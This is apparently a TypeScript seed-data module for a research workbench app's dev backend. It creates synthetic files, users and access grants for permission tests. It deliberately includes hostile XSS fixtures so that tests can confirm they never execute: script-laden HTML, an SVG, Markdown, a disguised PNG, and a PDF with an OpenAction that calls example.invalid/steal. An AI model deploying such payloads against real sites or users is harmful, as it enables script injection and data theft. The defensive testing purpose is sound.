import { deflateSync } from "node:zlib";
import { DEV_SEED } from "@arp/shared-types";
import { Store } from "./store.ts";

/** Synthetic seed data (v0.2 dev rule 12). Includes the AC-05 hostile fixtures. */

/** Marker the hostile fixtures try to write; E2E tests assert it never appears (AC-05). */
export const XSS_MARKER = "ARP_XSS_EXECUTED";

const HOSTILE_HTML = `<!doctype html>
<html><head><title>Hostile report</title>
<script>document.title = "${XSS_MARKER}"; parent.postMessage("${XSS_MARKER}", "*");</script>
<script src="https://example.invalid/evil.js"></script>
<style>body{font-family:sans-serif}</style></head>
<body onload="document.body.dataset.xss='${XSS_MARKER}'">
<h1>Quarterly underfill report (synthetic)</h1>
<p>This fixture contains inline, external and event-handler scripts. None of them may run.</p>
<img src="x" onerror="fetch('/api/v1/me')">
<form action="https://example.invalid/steal"><input name="q"><button>Submit</button></form>
<a href="#" target="_top" onclick="top.location='https://example.invalid'">navigate top</a>
</body></html>
`;

const HOSTILE_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="120" onload="document.documentElement.dataset.xss='${XSS_MARKER}'">
<script>parent.postMessage("${XSS_MARKER}", "*");</script>
<rect width="200" height="120" fill="#4f7cac"/>
<text x="16" y="66" fill="white" font-family="sans-serif" font-size="16">Synthetic figure</text>
</svg>
`;

const SAMPLE_CSV = `sample_id,temperature_c,viscosity_pa_s,flow_time_s
S-001,90,0.42,31.2
S-002,95,0.37,28.9
S-003,100,0.33,26.1
S-004,105,0.29,24.4
S-005,110,0.26,22.8
`;

const PROCESS_FLOW_MD = `# Underfill process flow (synthetic)

\`\`\`mermaid
flowchart LR
  A[Dispense] --> B[Capillary flow]
  B --> C{Voids?}
  C -- no --> D[Cure at 150 °C]
  C -- yes --> A
\`\`\`
`;

const SAMPLE_MD = `# Underfill notes (synthetic)

- Viscosity falls as temperature rises.
- Flow time tracks viscosity.

<script>document.title = "${XSS_MARKER}"</script>
<img src="x" onerror="document.title='${XSS_MARKER}'">
`;

const REFLOW_MD = `# Reflow profile (synthetic)

1. Preheat to 150 °C over 90 s.
2. Peak at 245 °C for 20 s.
`;

const MATERIALS_CSV = `material,cte_ppm_per_k,modulus_gpa
underfill-A,28,9.1
underfill-B,32,7.4
`;

/** Builds a valid PNG (solid colour) without external dependencies. */
export function makePng(width: number, height: number, rgb: [number, number, number]): Buffer {
  const crcTable = Array.from({ length: 256 }, (_, n) => {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    return c >>> 0;
  });
  const crc32 = (buf: Buffer) => {
    let c = 0xffffffff;
    for (const b of buf) c = crcTable[(c ^ b) & 0xff]! ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
  const chunk = (type: string, data: Buffer) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type, "latin1"), data]);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(td));
    return Buffer.concat([len, td, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // colour type RGB
  const row = Buffer.concat([Buffer.from([0]), Buffer.alloc(width * 3).fill(Buffer.from(rgb))]);
  const raw = Buffer.concat(Array.from({ length: height }, () => row));
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk("IHDR", ihdr),
    chunk("IDAT", deflateSync(raw)),
    chunk("IEND", Buffer.alloc(0)),
  ]);
}

/**
 * Builds a one-page PDF with a line of text, without dependencies. `openActionJs` adds a document-level
 * JavaScript OpenAction: the AC-05 hostile PDF fixture, which must never run (PDF.js scripting stays off).
 */
export function makePdf(text: string, openActionJs?: string): Buffer {
  const esc = (t: string) => t.replace(/[\\()]/g, (c) => "\\" + c);
  const content = `BT /F1 18 Tf 24 72 Td (${esc(text)}) Tj ET`;
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R${openActionJs ? " /OpenAction 5 0 R" : ""} >>`,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 360 144] /Contents 4 0 R /Resources << /Font << /F1 6 0 R >> >> >>",
    `<< /Length ${content.length} >>\nstream\n${content}\nendstream`,
    `<< /S /JavaScript /JS (${esc(openActionJs ?? "")}) >>`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
  ];
  let out = "%PDF-1.4\n";
  const offsets: number[] = [];
  objects.forEach((body, i) => {
    offsets.push(Buffer.byteLength(out, "latin1"));
    out += `${i + 1} 0 obj\n${body}\nendobj\n`;
  });
  const xref = Buffer.byteLength(out, "latin1");
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  out += offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("");
  out += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

export interface SeedIds {
  researcher: string;
  outsider: string;
  ap6: string;
  ap3: string;
  methods: string;
}

export function seed(store: Store): SeedIds {
  // Fixed IDs shared with the real API's dev seed, so the web app can mix both backends (ticket 09).
  const { users: U, workbenches: W } = DEV_SEED;
  const researcher = store.addUser(U.researcher.displayName, false, U.researcher.id);
  const outsider = store.addUser(U.outsider.displayName, false, U.outsider.id);

  const ap6 = store.createWorkbench(researcher, W.ap6.name, W.ap6.id).id;
  store.writeFile(researcher, ap6, "/data/sample.csv", Buffer.from(SAMPLE_CSV));
  store.writeFile(researcher, ap6, "/notes/readme.md", Buffer.from(SAMPLE_MD));
  store.writeFile(researcher, ap6, "/notes/process-flow.md", Buffer.from(PROCESS_FLOW_MD));
  store.writeFile(researcher, ap6, "/reports/hostile.html", Buffer.from(HOSTILE_HTML));
  store.writeFile(researcher, ap6, "/figures/hostile.svg", Buffer.from(HOSTILE_SVG));
  store.writeFile(researcher, ap6, "/figures/chart.png", makePng(64, 40, [79, 124, 172]));
  // HTML disguised as a PNG: sniffing must refuse to treat it as an image (AC-05).
  store.writeFile(researcher, ap6, "/figures/disguised.png", Buffer.from(HOSTILE_HTML));
  store.writeFile(researcher, ap6, "/reports/summary.pdf", makePdf("Synthetic underfill summary"));
  // A PDF whose OpenAction runs JavaScript (AC-05): PDF.js renders it with scripting disabled.
  store.writeFile(researcher, ap6, "/reports/hostile.pdf", makePdf("Hostile PDF fixture", `app.alert('${XSS_MARKER}'); this.submitForm('https://example.invalid/steal');`));

  // A workbench the researcher is NOT a member of (AC-01 / AC-17 negative cases).
  const ap3 = store.createWorkbench(outsider, W.ap3.name, W.ap3.id).id;
  store.writeFile(outsider, ap3, "/data/confidential.csv", Buffer.from("id,value\n1,42\n"));

  // A workbench where the researcher is only a viewer (role-matrix cases: can't rename or write).
  const methods = store.createWorkbench(outsider, W.methods.name, W.methods.id).id;
  store.addMember(methods, researcher, "viewer");
  store.writeFile(outsider, methods, "/protocols/reflow-profile.md", Buffer.from(REFLOW_MD));

  // Read-only grants into CoWoS-AP6 from a workbench the researcher can't open (PR-5.9, ADR-009).
  const sharedFile = store.writeFile(outsider, ap3, "/reference/material-properties.csv", Buffer.from(MATERIALS_CSV));
  store.addGrant(ap3, { type: "file", id: sharedFile.file_id! }, { type: "workbench", id: ap6 });
  store.writeFile(outsider, ap3, "/standards/jedec-notes.txt", Buffer.from("Synthetic standards notes.\n"));
  store.addGrant(ap3, { type: "folder", id: store.ensureFolderPath(ap3, "standards") }, { type: "workbench", id: ap6 });

  // A past chat with every transcript entry kind, including an interrupted, repaired turn (PR-3.5a).
  store.chat.seedPastSession(researcher, ap6);

  return { researcher, outsider, ap6, ap3, methods };
}
